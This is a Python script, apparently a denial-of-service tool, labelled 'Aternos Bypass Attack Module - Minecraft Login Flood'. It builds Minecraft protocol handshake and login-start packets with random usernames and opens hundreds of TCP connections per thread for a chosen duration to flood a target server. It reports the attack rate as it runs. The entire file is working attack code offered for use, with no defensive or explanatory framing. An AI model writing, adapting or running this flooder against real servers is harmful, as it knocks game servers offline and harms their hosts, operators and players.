#!/usr/bin/env python3
"""
Aternos Bypass Attack Module - Minecraft Login Flood
"""
import socket
import threading
import time
import random
import argparse
import sys
import struct
import string

# Helper functions for Minecraft protocol
def pack_varint(data):
    """Packs an integer into a VarInt."""
    ordinal = b''
    if data == 0:
        return b'\x00'
    while data != 0:
        byte = data & 0x7F
        data >>= 7
        ordinal += struct.pack('B', byte | (0x80 if data > 0 else 0))
    return ordinal

def pack_string(data):
    """Packs a string into a VarInt-prefixed string."""
    encoded = data.encode('utf8')
    return pack_varint(len(encoded)) + encoded

def pack_packet(packet_id, data):
    """Packs data into a Minecraft packet."""
    data = pack_varint(packet_id) + data
    return pack_varint(len(data)) + data

class AternosBypassAttack:
    def __init__(self, target, port, threads, duration):
        self.target = target
        self.port = int(port)
        self.threads = int(threads)
        self.duration = self.parse_duration(duration)
        self.running = True
        self.packets_sent = 0
        # Using protocol version 754 (1.16.5) for simplicity and wide compatibility
        self.protocol_version = 754 

    def parse_duration(self, duration_str):
        """Parses duration in seconds"""
        if duration_str.endswith('s'):
            return int(duration_str[:-1])
        elif duration_str.endswith('m'):
            return int(duration_str[:-1]) * 60
        elif duration_str.endswith('h'):
            return int(duration_str[:-1]) * 3600
        else:
            return int(duration_str)

    def generate_handshake(self):
        """Generates a Minecraft handshake packet."""
        # Handshake packet (ID 0x00), State 2 is for login
        data = pack_varint(self.protocol_version)
        data += pack_string(self.target)
        data += struct.pack('>H', self.port)
        data += pack_varint(2) # Next state: 2 (login)
        return pack_packet(0x00, data)

    def generate_login_start(self, username):
        """Generates a Minecraft login start packet."""
        # Login Start packet (ID 0x00)
        data = pack_string(username)
        return pack_packet(0x00, data)

    def attack_thread(self):
        """Attack thread - sends a high volume of login attempts."""
        end_time = time.time() + self.duration
        addr = (self.target, self.port)
        
        handshake_packet = self.generate_handshake()
        # Pre-generate some login packets to reduce CPU load in the loop
        login_packets = [self.generate_login_start(''.join(random.choices(string.ascii_letters + string.digits, k=12))) for _ in range(100)]
        n_logins = len(login_packets)

        while self.running and time.time() < end_time:
            sockets = []
            try:
                # Create a batch of connections for high PPS
                for i in range(500):
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        sock.connect(addr)
                        
                        # Send Handshake and Login Start to initiate a login sequence
                        sock.sendall(handshake_packet)
                        sock.sendall(login_packets[i % n_logins])
                        
                        self.packets_sent += 1
                        sockets.append(sock)
                    except Exception:
                        try:
                            sock.close()
                        except Exception:
                            pass
                # Close sockets after sending the batch
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
            except Exception:
                pass
            finally:
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
    
    def start(self):
        """Launches the attack"""
        print(f"[*] Launching Aternos Bypass on {self.target}:{self.port}")
        print(f"[*] Threads: {self.threads}")
        print(f"[*] Duration: {self.duration}s")
        print("[*] Simulating Minecraft login attempts...")
        print("[*] Attack in progress...")
        
        threads = []
        for i in range(self.threads):
            t = threading.Thread(target=self.attack_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        start_time = time.time()
        try:
            while self.running and time.time() < start_time + self.duration:
                time.sleep(1)
                elapsed = time.time() - start_time
                rate = self.packets_sent / elapsed if elapsed > 0 else 0
                remaining = self.duration - elapsed
                sys.stdout.write(f"\r\033[96m[*]\033[0m Attack Running | \033[93mLogins: {self.packets_sent}\033[0m | \033[92mRate: {rate:.2f} l/s\033[0m | \033[91mTime: {remaining:.0f}s\033[0m   ")
                sys.stdout.flush()
        except KeyboardInterrupt:
            pass
            
        self.running = False
        
        for t in threads:
            t.join(timeout=1)
        
        print(f"\n[*] Attack finished!")
        print(f"[*] Total login attempts sent: {self.packets_sent}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='Aternos Bypass Attack')
    parser.add_argument('--target', required=True, help='Target IP or URL')
    parser.add_argument('--port', required=True, help='Port (usually 25565)')
    parser.add_argument('--threads', required=True, help='Number of threads')
    parser.add_argument('--duration', required=True, help='Duration (e.g., 60s)')
    
    args = parser.parse_args()
    
    attack = AternosBypassAttack(args.target, args.port, args.threads, args.duration)
    attack.start()